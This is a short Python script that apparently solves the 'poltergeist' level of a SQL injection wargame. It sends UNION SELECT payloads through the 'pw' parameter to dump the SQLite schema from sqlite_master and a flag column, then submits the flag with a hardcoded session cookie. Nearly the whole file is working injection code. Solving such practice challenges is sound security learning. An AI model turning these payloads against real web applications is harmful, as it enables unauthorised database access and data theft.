import requests
import re

url = "https://los.rubiya.kr/chall/poltergeist_a62c7abc7e6ce0080dbf0e14a07d1f1d.php"

def req(pw):
    res = requests.get(url, params={
        'pw': pw
    }, cookies={'PHPSESSID': '162bkd3sg78lfq6ie2d4f7rdk1'})

    return res.text

def leak(payload):
    resp = req(f"' {payload}--").replace("\n", ' ')

    try:
        return re.findall(r'Hello (.+)</h2>', resp)[0]
    except:
        return resp


print(leak("union select sql from sqlite_master where name='flag_70c81d99'"))
flag = leak('union select flag_0876285c from flag_70c81d99')

resp = req(flag)

if "clear" in resp.lower():
    print("> Success")